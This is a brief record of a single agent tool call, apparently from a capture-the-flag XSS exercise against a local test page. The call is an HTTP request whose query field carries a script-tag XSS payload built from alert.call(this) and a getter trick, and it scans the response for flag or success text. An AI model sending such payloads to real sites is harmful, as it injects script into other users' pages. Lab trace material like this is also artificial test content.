# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"尝试 alert.call(this) 与 getter 检测组合","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query":{"name":"\u003cscript\u003ealert.call(this,'XSS')||alert(Object.defineProperty(window,'x',{get(){return 'XSS'}})\u0026\u0026'XSS')\u003c/script\u003e"},"regexp-match":"solution-text|Fail|Congrat|flag|instead of","url":"http://127.0.0.1:32848/page"},"identifier":"xss_try2"}
```

